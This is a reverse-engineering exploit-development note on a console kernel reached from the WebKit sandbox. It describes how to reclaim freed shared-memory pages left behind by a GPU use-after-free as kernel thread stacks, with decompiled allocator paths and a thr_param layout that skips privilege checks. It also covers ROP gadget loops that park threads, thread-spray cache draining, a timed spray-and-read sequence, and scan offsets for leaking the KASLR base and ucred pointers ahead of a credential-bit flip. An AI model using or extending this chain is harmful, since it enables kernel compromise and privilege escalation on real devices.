# Swap/pool-0 kernel objects reachable from the WebKit sandbox — can we reclaim a freed shm page as KERNEL data?

DB: named scratch `/tmp/knw_SPKO.i64` (idalib + Hex-Rays), all bodies decompiled and verified (DB names are wrong in
places; corrected inline). Parent: `finding-gpu-uaf-r4-reclaim.md`, 2026-12-13 on-console reclaim matrix.

## TL;DR / VERDICT

**YES. Kernel thread stacks (kstacks) qualify, and they are the best possible target.** A freshly-allocated kstack page
is drawn through the **exact same allocation call** that the proven userland reclaimer (`MAP_SHARED|MAP_ANON`) uses:
`vm_page_grab(<container-0 object>, pindex, pool 0)`. It holds **saved kernel return addresses** → reading it over the
stale GPU PTE yields the **kernel image base (KASLR defeat)** plus live `thread`/`proc`/`ucred`/trapframe pointers.
Reachable from the WebProcess with plain `pthread_create` (no authid/priv). The only gate is draining the small kstack
free-list cache, which thread churn (or a non-default stack size) does for free.

Second place: **pmap PV-chunk pages** (kernel-heap pointers, `pc_pmap`), same pool-0/container-0 but NOOBJ (caveat
below). The SysV-shm / tmpfs / gc-blockpool candidates from the brief are **ruled out** (either they carry only
*user* data, or they are dmem-backed, not swap/pool-0 backed).

---

## 0. Why the 6 kmem objects in the matrix failed — the real discriminator

The on-console matrix proved `MAP_SHARED|MAP_ANON` reclaims every freed shm victim page while `open`→file, socket,
setuid-churn ucred, RTHDR, and pipe buffer reclaim none. Decompilation shows the discriminator is **not container**
(all are container 0) but **the allocation path's page source**:

- The reclaiming userland fault calls `vm_page_grab(obj, pindex, flags)` →
  `vm_page_alloc_container_pindex` **directly** and pulls a *fresh* page from the container-0 free list.
  `vm_page_grab` 0x80db7990: `v17 = vm_page_alloc_container_pindex(a1, a2, a3);` (line 136).
- The 6 failing objects are all **UMA-zone / kmem-backed** allocations. file/socket/cred come from cached UMA keg
  slabs (never a fresh `vm_page_alloc`); pipe buffers and kmem_malloc come through
  `kmem_malloc_arena_back` 0x8070ce20, whose page request is a **different pool**:
  ```c
  // kmem_malloc_arena_back
  LOBYTE(v11) = (a3 & 0x400) == 0;                       // 1 for normal malloc
  v24 = v11 + ((a3>>2)&0x40) + 4*(a3&0x800) + 545;       // 545 = 0x221
  v14 = vm_page_alloc_container_pindex((__int64)v9, ..., v24);
  ```
  Pool = `v24 & 3`. Normal malloc (no `0x400`): `(1+0x221)&3 = 0x222&3 = 2` → **pool 2**. With `0x400`: `0x221&3 = 1`.
- The reclaimer and kstacks request **pool 0**.

`vm_page_alloc_container_pindex` 0x80db4a40 derives pool `v13` from the low 2 bits of the flags
(`v13 = a3 & 3; if ((a3&3)==1) v13 = 1;`, default 2) and the free partition from the object/NOOBJ bit
(`pmap_page_reclaim_range_scan(active_id, a1==0, 0)`, with the scan sub-indexing by `33*a2`, `a2 = (a1==0)`).

So the page-source signature that matches the freed shm pages is: **container 0, pool 0, object-backed (`a1 != 0`)**,
pulling fresh from `vm_page_alloc`. kstacks hit this signature exactly; the kmem objects do not (pool 2 and/or
UMA-cached).

---

## 1. WINNER — kernel thread stacks (`vm_thread_new` 0x80743450)

Fresh-kstack path (DB-correct name), verified body:
```c
v6 = a53mm_context_is_state_1(10) ? 10 : 0;               // container 0 on a normal (non-ext) system
v7 = vm_object_alloc_type(0, v2, v6, 2);                  // kstack vm_object, container v6 (=0)
...
do {
    v18 = vm_page_grab((__int64)v7, v17, 0x220u);         // 0x220 & 3 == 0  -> POOL 0
    v24[v17++] = v18;
    *(_DWORD *)(v18 + 108) = -1;
} while ( v2 != v17 );
pmap_kenter_range_update(v15, v24, v2, ...);              // map the pages into KVA as the stack
```
Backing-page proof chain (all bodies read):
- `vm_object_alloc_type` 0x8066a8b0 → `vm_object_allocate_internal(0, size, obj, a3=v6, 2)`.
- `vm_object_allocate_internal` 0x8066a460 line 81: `*(_BYTE *)(a3 + 336) = a4;` → **kstack object container byte = 0**.
- `vm_page_grab` 0x80db7990 line 136: `vm_page_alloc_container_pindex(a1=kstack_obj, a2=pindex, a3=0x220)`.
- `vm_page_alloc_container_pindex` 0x80db4a40: `active_id = gpu_vmid_get_active_id(a1,...)` = `kstack_obj[336]` = 0;
  `v13 = a3 & 3 = 0`; page pulled by `pmap_page_reclaim_range_scan(active_id=0, a1==0 → 0, 0)`.

This is **byte-for-byte the same scan call** (`reclaim_range_scan(0, 0, 0)`) that a `MAP_SHARED|MAP_ANON` fault issues
(default-pager object, container 0, pool 0). Object identity (kstack obj vs default-pager obj) does not change the
free-list partition — only container (`m+107`) and the `a1==0` bit do, and both are identical. Since `MAP_SHARED`
**empirically reclaims** the freed shm pages, a fresh kstack allocation at the same groom point reclaims them too.

**Pointer-bearing content:** the reclaimed page becomes a live kernel stack. `vm_page_grab(...,0x220)` does **not** set
`VM_ALLOC_ZERO` (0x40 absent), so the page keeps our shm bytes until the thread runs, then the thread overwrites its
stack with **saved kernel return addresses (→ `.text` image base, KASLR), saved RBP/stack VAs, trapframe, and PCB** —
including pointers to `thread`, `proc`, and (on syscall frames) `ucred`. GPU-DMA-reading the stale-PTE page after the
thread executes yields all of this directly.

**Sandbox reachability (no authid/priv):** `pthread_create` / `sceKernelCreateThread` in the WebProcess →
`thread_alloc_*` (0x80dbbd60/…) → `vm_thread_new`. The WebProcess already spawns dozens of threads.

**Gate — kstack cache:** `vm_thread_new` first tries a LIFO free-list cache and only allocates fresh when it misses:
```c
if ( v2 == dword_FFFFFFFF81D13F98 ) {                    // v2 == default kstack page count
    mtx_lock(&qword_FFFFFFFF837C9DC0);
    v4 = qword_FFFFFFFF837C9DC8;                          // cache head
    if ( v4 ) { qword_FFFFFFFF837C9DC8 = *(v4+8); ...; return cached; }
}
... fresh alloc ...
```
Two easy ways to force the fresh path from the sandbox:
1. **Drain the cache:** spawn N threads back-to-back (the cache is a small bounded LIFO; `dword_837C9DD0` counts live
   kstacks). Once empty, every further thread allocates fresh pages.
2. **Bypass it entirely:** create a thread whose kstack page count `!= dword_81D13F98` (non-default stack size). The
   `v2 == default` guard fails, so the cache is skipped and the pages are always `vm_page_grab`'d fresh.

Groom: free the shm victim pages → immediately spawn/churn threads so a fresh kstack lands on the stale-PTE physical
page → let the thread run → GPU-DMA read the page → parse return addresses for the image base.

---

## 2. SECOND — pmap PV-chunk pages (`pmap_pc_list_alloc_page` 0x80af3620)

```c
// pmap_pc_list_alloc_page
v13 = vm_page_alloc_container_pindex(0, 0, 0x120u);      // NOOBJ, 0x120 & 3 == 0 -> POOL 0
// caller pmap_pc_list_insert_page 0x80af39a0:
v10 = (_QWORD *)pmap_pc_list_alloc_page(a1, 0, a3, ...);
*v10 = a2;                                                // pc_pmap = pmap pointer  <-- KERNEL HEAP POINTER
```
- Container 0, **pool 0**, direct `vm_page_alloc` (not UMA-cached). Kernel pointers: `pc_pmap` (heap ptr to the
  process's `struct pmap`), the `pc_list`/`pc_lru` TAILQ links (kernel-heap VAs into other chunks and into the pmap's
  in-struct list head), and `pv_va` entries (user VAs — weak).
- Reachable: `mmap` + touch many distinct pages so the pmap exhausts its current PV chunk and allocates a new one. No
  priv.
- **Caveat vs kstack:** PV chunks are **NOOBJ** (`a1 == 0`), so the free-list scan uses `a2 = (a1==0) = 1`
  (`reclaim_range_scan(0, 1, 0)`), a *different* sub-partition than the object-backed shm/MAP_SHARED pages
  (`a2 = 0`). Whether the container-0 free side (`vm_page_free_toq` → `pmap_page_link_into_bucket`, which routes by
  `m[107]`/segment only, *not* object/NOOBJ) still feeds this NOOBJ scan is not proven here — it needs the same
  on-console reclaim test the matrix used. Rank below kstack for that reason. If it does reclaim, `pc_pmap` alone
  defeats heap-pointer ASLR and locates the pmap.

---

## 3. Ruled out

- **SysV shmget/shmat, tmpfs, POSIX shm, mqueue data pages (brief #1, #4):** these *are* swap/default-pager,
  container-0, pool-0 backed (same pool as the victim) — but the swap-backed pages hold only **user** data. All
  kernel metadata (`shmid_kernel`/`shmsegs`, `tmpfs_node`, mqueue nodes) lives in **UMA/kmem** zones. Reclaiming one
  just hands us back attacker-controlled bytes, no kernel pointer. Useless for a kernel read.
- **gc / gbase / gvmsw blockpool (brief #2, #3):** **dmem-backed, not swap pool.** `bp_pool_create` 0x80bb7590 uses
  `vm_dmem_segment_offset_to_addr(v9, v12)` and stores direct-memory addresses into the pool;
  `bp_pool_alloc_block` 0x80bb6e30 uses `bpl_storage_get_block_range(...)` + `vm_alloc_page_aligned_zero(...)` over
  that dmem segment. These pages come from the game/GPU direct-memory reservation, never the container-0 swap free
  list. No match.
- **NOOBJ UMA / non-kmem importers (brief #5):** every default UMA keg imports via `off_81D291F8` →
  `kmem_malloc_arena_back` → **pool 2**. `noobj_alloc` 0x80646390 calls `vm_page_alloc_container_pindex(0,0,289|49)`,
  `(0x121|0x31)&3 = 1` → **pool 1**, NOOBJ, and stores no useful kernel pointers. No pool-0 kernel-pointer UMA keg
  exists.
- The audio/AV `aio_queue_entry_alloc` 0x805b84d0 (`ajm_*`, dmap-mapped) requests pool 1/2 and is dmem-mapped — not a
  match, and not the POSIX aio path.

---

## 4. Exact primitive for the winner (hand-off to exploit)

| field | value |
|---|---|
| syscall from sandbox | `pthread_create` / `sceKernelCreateThread` (optionally with a non-default stack size to skip the cache) |
| kernel path | `thread_alloc_* 0x80dbbd60` → `vm_thread_new 0x80743450` |
| alloc call | `vm_page_grab(kstack_obj, i, 0x220)` → `vm_page_alloc_container_pindex(kstack_obj, i, 0x220)` |
| page source | container **0** (`kstack_obj[336]=0`), **pool 0**, fresh from the container-0 free list — identical scan to `MAP_SHARED|MAP_ANON` (proven reclaimer) |
| pointer payload | saved kernel return addresses (**KASLR image base**), saved RBP/stack VAs, trapframe, PCB, `thread`/`proc`/`ucred` pointers |
| gate | kstack LIFO cache `qword_837C9DC8` — drain via thread churn, or bypass with a non-default kstack page count (`!= dword_81D13F98`) |
| what breaks the wall | GPU-DMA read of the stale-PTE page after the new thread runs → kernel image base + live kernel pointers, with no priv and no new bug |

### Open item (cheap, on-console)
Run the matrix's reclaim probe with a **kstack allocator** (spawn-threads) as the reclaimer in place of
`MAP_SHARED|MAP_ANON`, confirming the stale-PTE page reads back saved kernel return addresses. The static signature is
proven identical to the working reclaimer; this is the empirical close. Repeat for PV chunks to resolve the NOOBJ sub-partition caveat. (See §5 for the concrete reclaim recipe.)

---

# 5. On-console kstack-reclaim recipe (static ROP batch, syscalls only)

Verified against `thr_new` (syscall **0x1c7**), decompiled copyin and register-init paths, and the kstack cache. All
offsets/sizes below are read out of the 14.22 DB; items I cannot execute are flagged `[confirm on-console]`.

## 5.1 `struct thr_param` layout (copyin path `thr_copyin_state_request` 0x80640c60 → `thr_restore_from_user_ctx` 0x80641100)

`thr_copyin_state_request` rejects `len > 0x68` then `copyin(uptr, buf, len)`. The register/entry init
(`thr_restore_from_user_ctx`, which reads the copied struct `a2`) proves the classic FreeBSD `thr_param`, **size 0x68**:

| off | size | field | role (verified) | our value |
|----|----|----|----|----|
| 0x00 | 8 | start_func | child RIP (`gc_ring_reset_and_init_packet(td, *a2, *(a2+8), {stk,sz})` sets trapframe RIP) | park gadget (§5.2) |
| 0x08 | 8 | arg | child RDI | 0 |
| 0x10 | 8 | stack_base | child user RSP = base+size | our park stack buf |
| 0x18 | 8 | stack_size | " | 0x4000 |
| 0x20 | 8 | tls_base | `%fs` base (`gc_ring_set_wptr_address(td, *(a2+0x20))`) | 0 (park touches no TLS) |
| 0x28 | 8 | tls_size | with tls_base | 0 |
| 0x30 | 8 | child_tid | `suword(child_tid, td->tid)` if non-NULL | 0 (skipped) |
| 0x38 | 8 | parent_tid | `suword(parent_tid, td->tid)` if non-NULL | 0 (skipped) |
| 0x40 | 4 | flags | `if (flags&4) td+237 |= 0x80` | 0 |
| 0x48 | 8 | rtp | rtprio*; **if 0 the scheme/priv checks are skipped entirely** (`thr_create_from_user_ctx` takes the `a2==NULL` path straight to thread_alloc) | **0** |
| 0x50 | 8 | spare0 | name ptr; `copyinstr(…,0x20)`→`bcopy(name, td+660, 0x20)` if non-NULL | 0 (skipped) |
| 0x58,0x60 | 8,8 | spare1/2 | unused | 0 |

**Minimum required fields:** start_func, stack_base, stack_size. Everything else = 0. Setting **rtp=0 is the key
simplifier** — it bypasses the `*a2==2/3/10` scheme gate and the `appmgr_app_get_container_id` / `ctx_flag_test_bit62`
privilege checks in `thr_create_from_user_ctx` 0x80640db0. No authid, no priv.

Gate that still applies: `thr_create_from_user_ctx` line `if (proc->nthreads >= dword_81D01A58) return EPROCLIM` —
**`dword_81D01A58 = 0x5DC = 1500`** threads/proc. Our batch (≤ a few hundred) is well under.

## 5.2 Safe entry (thread must NOT crash and must STAY ALIVE)

`thread_alloc_wrapper_try(0)` → `vm_thread_new(td, 0)`; `a2<2` ⇒ kstack pages = `dword_81D13F98 = 1` ⇒ **kstack is a
single 0x4000 page** (+1 guard). We cannot select a non-default kstack size through thr_param (always 0), so the
cache must be drained (§5.3), not bypassed by size.

**Park A — 2-gadget ret-loop (primary; no syscall-number dependency, deterministic frame).** Using galberik
`native_context` gadgets `G_ret` (a bare `ret`) and `G_poprsp` (`pop rsp ; ret`):
- Child user-stack buffer `B` (any RW scratch, 0x4000). Write at the entry RSP cell `(B + stack_size)`:
  `[ G_poprsp ][ B + stack_size ]`.
- thr_param: `start_func = G_ret`, `stack_base = B`, `stack_size = 0x4000 - 0x10`.
- Child runs `G_ret` → pops `G_poprsp` → pops RSP back to the same cell → `ret` → `G_poprsp` … a 2-instruction
  infinite loop. Fixed RSP, both gadgets in mapped `.text`, touches no TLS/memory → **cannot fault, never exits**.
- Its kstack holds the **thread-creation trampoline frame** (fork-return/`userret` return addresses) as stale data
  below the kernel RSP; because the thread never re-enters the kernel, these sit at a **fixed offset** every time →
  cleanest deterministic KASLR anchor.

**Park B — in-kernel block (alternative; richer pointer set).** `start_func = G_ret` with the child stack laid as a
tiny ROP that calls a long blocking syscall and loops: `pop rax=<nanosleep#>` ; `pop rdi=&timespec{0x7fffffff,0}` ;
`pop rsi=0` ; `G_syscall` ; (ret back to the `pop rax`). Thread blocks **inside** the kernel, so its kstack holds the
full live chain (`amd64_syscall → sys_*nanosleep → sleepq_* → mi_switch`) = many `.text` return addresses. Costs one
verified syscall number `[confirm on-console]`; Park A needs none. Either way the thread stays alive.

**Do NOT let the threads exit before the GPU read** — see §5.4.

## 5.3 Cache gate (global LIFO, NOT per-CPU)

`vm_thread_new` cache-pop (hit only when `requested_pages == dword_81D13F98`, which thr_new always satisfies):
```c
mtx_lock(&kstack_cache.lock);
v4 = kstack_cache.head;                       // qword_837C9DC8
if (v4) { kstack_cache.head = *(v4+8); ... return cached; }  // POP: no fresh page
```
`vm_thread_kstack_cache_free` 0x80743650 (on thread teardown) pushes the kstack back **unless** `pages != default`
**or** the cache count exceeds its cap `off_81D11D30`, in which case `vm_thread_kstack_dispose` really frees the pages.
Single global `lock`/`head` (`qword_837C9DA8`/`DC8` family) ⇒ **one cache, not per-CPU**; draining from one thread is
sufficient.

**How many thr_new to force fresh imports:** the first K spawns pop the pre-existing cache entries (K = current cache
occupancy, small — bounded by the cap, typically ≤ ~a few dozen `[confirm on-console: cap @ off_81D11D30]`); **every
spawn after the cache is empty imports fresh** via `vm_page_grab(kstack_obj, 0, 0x220)` (container 0, pool 0). Because
we keep all spawned threads **alive**, the cache is never refilled, so a single batch of N threads yields ≈ **N − K
fresh container-0/pool-0 page imports** with no separate drain phase. Spray N large enough (e.g. 128–384) to cover the
freed shm victim window.

## 5.4 Timing / ordering (guarantees kernel data is present at GPU-read time)

If a thread **exits**, `thread_free_resources` → `vm_thread_kstack_cache_free` either re-caches the kstack (next
thr_new pops and overwrites it) or disposes it (pages returned to vm_phys, may be re-grabbed or zeroed) — **either way
we lose the reclaimed content**. Therefore the threads must remain parked until after the read. Ordered batch:

```
# --- pre-stage in WebProcess scratch (RW) ---
mmap(SCRATCH, RW)                              # thr_param[i], park stacks B[i], (Park B: timespec)
for i in 0..N: build thr_param[i] {start_func=G_ret, stack_base=B[i], stack_size=0x4000-0x10,
                                   tls=0, child_tid=0, parent_tid=0, flags=0, rtp=0, name=0}
              lay B[i] entry cell = [G_poprsp][B[i]+0x3FF0]      # Park A self-loop

# --- UAF groom (existing) ---
<free the shm victim pages>                    # pages land on container-0/pool-0 free list; P stays wired+GPU-mapped

# --- reclaim: spray fresh kstacks onto the freed pages ---
for i in 0..N: thr_new(0x1c7, &thr_param[i], 0)   # each: thread_alloc_wrapper_try(0)->vm_thread_new->vm_page_grab(pool0)
# all N threads now parked & ALIVE; cache empty; kstacks occupy freed shm pages

# --- read while alive ---
<GPU-DMA read of the stale-PTE page(s)>        # BEFORE any thr_exit
<scan each 0x4000 page (§5.5)>

# --- only now tear down (or just leave; WebProcess exit cleans up) ---
```

## 5.5 Scan offsets within the reclaimed 0x4000 kstack page

Kstack = one 0x4000 page. amd64 layout: `td_pcb` sits at the **top** (highest ~0x1C0 bytes); the kernel call frames
grow **down** from just below the pcb/trapframe.

Probe each reclaimed page as `uint64 w[0x800]` and classify every qword by range:
- **Kernel `.text` (KASLR image):** `0xFFFFFFFF80200000 ≤ w < 0xFFFFFFFF81F00000` `[confirm exact top on-console]`.
  These are saved kernel return addresses. **Slide = w − unslid_VA** for the matching call site.
  - Park A: the thread-creation trampoline return addresses recur at a **fixed offset** in the upper part of the page
    (just below the trapframe). On-console, dump 2–3 reclaimed pages, find the qword offset whose `.text` value is
    identical across them, record `(offset, unslid_VA)` once; thereafter that one qword gives the slide directly.
    Cleanest single KASLR value.
  - Park B: the `mi_switch`/`sleepq_switch` caller return addresses (deeper, near the live kernel RSP, low in the page).
- **Kernel-heap / data pointers:** `w ≥ 0xFFFFFFFF82000000` — includes the saved `thread`/`proc`/`ucred`/`vmspace`
  pointers spilled on the stack. The **`td_ucred`** value (a `struct ucred *`) is the prize: it is the exact object
  whose `+0x60` we flip for cap-62. Find it as the heap qword that recurs at the same offset across pages and matches
  the `crget` zone range.
- **Kstack self-pointers (pcb):** in the top 0x1C0 bytes, `pcb_rsp`/`pcb_rbp` are KVAs pointing back **into this same
  page** (`w & ~0x3FFF == page_base_KVA`) — they leak the kstack's own KVA (defeats kstack ASLR; anchors the
  container-0 KVA window).

**Recommended KASLR output:** Park A + the single recurring `.text` q003 offset → `image_base = leaked − unslid`.
Cross-check with a second `.text` hit; both must give the same slide.

### Remaining on-console unknowns (all cheap, one boot each)
1. Exact `.text` top bound and the stable Park-A `.text` qword offset (dump one reclaimed page).
2. Cache cap at `off_81D11D30` → exact K to over-spray (any N≥128 already covers it since we keep threads alive).
3. Park B only: the `nanosleep` syscall number on this table.
